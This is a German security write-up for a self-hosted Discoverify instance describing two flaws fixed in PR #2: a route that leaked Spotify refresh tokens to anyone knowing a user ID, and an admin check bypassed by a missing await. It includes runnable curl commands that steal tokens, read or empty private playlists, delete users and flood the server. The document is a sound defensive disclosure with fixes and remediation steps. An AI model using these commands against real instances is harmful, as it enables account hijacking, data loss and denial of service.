# Sicherheitslücken im Original-Code (behoben in PR #2)

Beide Lücken stammen aus dem ursprünglichen Discoverify-Code. Die Beispiele unten zeigen, wie ein Angriff auf **deine eigene** Instanz ausgesehen hätte. `https://discoverify.example.com` steht für deine Domain, `philipp123` für deine Spotify-Benutzer-ID.

---

## 1. Refresh-Token für jeden abrufbar (`GET /getUser/:userId`)

### Das Problem

```js
// alt: routes/discoverDailyRoutes.js
router.get('/getUser/:userId', async function (req, res) {
  const user = await UserController.getUser(req.params.userId);
  if (user && user.userId) {
    return res.status(200).send({
      user: {
        userId: req.params.userId,
        refreshToken: user.refreshToken,   // <- geht an jeden raus
        ...
```

Die Route hat **nicht geprüft, wer fragt**. Es reichte, die Spotify-Benutzer-ID zu kennen. Die ist aber nicht geheim: Sie steht in jedem Spotify-Profil-Link (`open.spotify.com/user/philipp123`) und bei jeder öffentlichen Playlist als Besitzer.

### So hätte der Angriff ausgesehen

**Schritt 1: Den Refresh-Token abholen.** Man braucht keine Anmeldung, nur die ID:

```bash
curl https://discoverify.example.com/api/discover-daily/getUser/philipp123
# {"user":{"userId":"philipp123","refreshToken":"AQD3x...lange Zeichenkette...","playlistId":"..."}}
```

**Schritt 2: Daraus einen Zugangsschlüssel machen.** Ein Refresh-Token allein reicht bei Spotify normalerweise nicht, man braucht zusätzlich das Client Secret der App. Das musste der Angreifer aber gar nicht kennen, denn die App hat das selbst erledigt:

```bash
curl -X POST https://discoverify.example.com/api/discover-daily/accessToken \
  -H 'Content-Type: application/json' \
  -d '{"refreshToken":"AQD3x..."}'
# {"accessToken":"BQC9..."}   <- gültig für 1 Stunde, beliebig oft erneuerbar
```

**Schritt 3: Direkt mit Spotify arbeiten, als wärst du es.** Der Token hat die Rechte, die du der App beim Login gegeben hast (`user-top-read`, `user-read-recently-played`, `user-library-read`, `playlist-read-private`, `playlist-modify-public`, `playlist-modify-private`):

```bash
TOKEN=BQC9...
# Was du zuletzt gehört hast
curl -H "Authorization: Bearer $TOKEN" https://api.spotify.com/v1/me/player/recently-played
# Deine privaten Playlists
curl -H "Authorization: Bearer $TOKEN" https://api.spotify.com/v1/me/playlists
# Eine deiner Playlists leeren
curl -X PUT -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"uris":[]}' https://api.spotify.com/v1/playlists/<playlist-id>/items
```

Außerdem konnte der Angreifer mit dem Token alle „geschützten“ Discoverify-Routen benutzen, zum Beispiel deine Einstellungen ändern (`/updatePlaylistOptions`) oder dich abmelden (`/unsubscribe`).

### Warum das schlimm ist

- **Dauerhaft:** Ein Refresh-Token läuft nicht ab. Der Angreifer hätte also so lange Zugriff gehabt, bis du der App den Zugriff entziehst, und du hättest davon nichts gemerkt.
- **Kein Passwort nötig:** Dein Spotify-Passwort bleibt unberührt, deshalb hilft es auch nicht, es zu ändern.
- **Beim Original betroffen:** Auf der öffentlichen Seite discoverifymusic.com galt das für alle rund 4000 Nutzer.

Was der Token **nicht** kann: Passwort oder E-Mail ändern, dein Abo verwalten, Songs abspielen (dafür fehlen die Rechte).

### Die Lösung

`POST /getUser` mit `{ userId, accessToken }`. Der Server fragt Spotify, wem der Access-Token gehört (`GET /v1/me`), und antwortet nur, wenn das genau der angefragte Nutzer ist. Sonst kommt `403`. Wer deinen Token bekommen will, muss also schon als du angemeldet sein.

---

## 2. Admin-Prüfung hat nie gegriffen (fehlendes `await`)

### Das Problem

```js
async function isAdmin(userId, refreshToken) { ... }   // gibt ein Promise zurück

router.post('/forceUnsubscribeUser', async function (req, res) {
  const { userId, refreshToken, target } = req.body;
  if (!isAdmin(userId, refreshToken)) {                // <- kein await!
    return res.status(403).send('Invalid credentials');
  }
  ...
```

`isAdmin` ist `async` und liefert deshalb ein **Promise**, nicht `true` oder `false`. Ein Promise ist in JavaScript immer „truthy“. Damit war `!isAdmin(...)` **immer `false`**, die `403` kam nie, und jeder durfte die Admin-Funktion ausführen.

Zum Nachvollziehen:

```js
async function isAdmin() { return false; }
console.log(!isAdmin());        // false  -> Prüfung wird übersprungen
console.log(!(await isAdmin())); // true  -> so ist es richtig
```

Betroffen waren `/migration`, `/forceNoUpdate`, `/forceSingle`, `/forceUnsubscribeUser`, `/count` und `/cleanCorrupted`.

### So hätte der Angriff ausgesehen

Man braucht keine Zugangsdaten, ein leerer Body reicht:

```bash
# Dich als Nutzer löschen: Einstellungen, Filter und Playlist-Zuordnung sind weg
curl -X POST https://discoverify.example.com/api/discover-daily/forceUnsubscribeUser \
  -H 'Content-Type: application/json' -d '{"target":"philipp123"}'

# Herausfinden, wie viele Nutzer es gibt
curl -X POST https://discoverify.example.com/api/discover-daily/count \
  -H 'Content-Type: application/json' -d '{}'

# Den Server und dein Spotify-API-Kontingent überlasten: 10.000 Durchläufe für alle Nutzer
curl -X POST https://discoverify.example.com/api/discover-daily/forceNoUpdate \
  -H 'Content-Type: application/json' -d '{"count":10000}'
```

Mit dem letzten Aufruf hätte man den Server lahmlegen können. Spotify hätte außerdem deine App wegen zu vieler Anfragen drosseln oder sperren können.

### Die Lösung

```js
if (!(await isAdmin(userId, refreshToken))) { ... }
```

Admin ist jetzt nur, wer `ADMIN_USERID` ist **und** dazu einen gültigen Token dieses Nutzers mitschickt. Ist `ADMIN_USERID` nicht gesetzt (der Normalfall bei dir), gibt es gar keinen Admin, und alle diese Routen antworten mit `403`.

---

## Weitere Absicherungen in PR #2

- `/subscribe` prüft, ob der mitgeschickte Refresh-Token wirklich dem angegebenen Nutzer gehört. Vorher konnte man einen Datensatz unter fremder ID anlegen.
- `ALLOWED_SPOTIFY_USERS`: Trägst du hier nur deine ID ein, kann sich niemand sonst anmelden.
- `/force` verlangt das Client Secret und lehnt ab, wenn keins konfiguriert ist. Vorher galt `undefined === undefined`, und die Prüfung lief ins Leere.
- Für alle Fälle gibt es automatische Tests: `backend/test/routes.test.js`.

## Falls du die alte Version schon irgendwo erreichbar laufen hattest

1. Spotify → Konto → **Apps verwalten** → der Discoverify-App den Zugriff entziehen. Damit werden alle Refresh-Tokens ungültig.
2. Im Spotify Developer Dashboard das **Client Secret neu erzeugen** und im Container eintragen.
3. Die neue Version starten und dich neu anmelden.

## Die wichtigste Lehre

Eine Route, die Daten eines Nutzers herausgibt, muss **beweisen lassen, dass der Fragende dieser Nutzer ist**. Eine ID zu kennen ist kein Beweis.
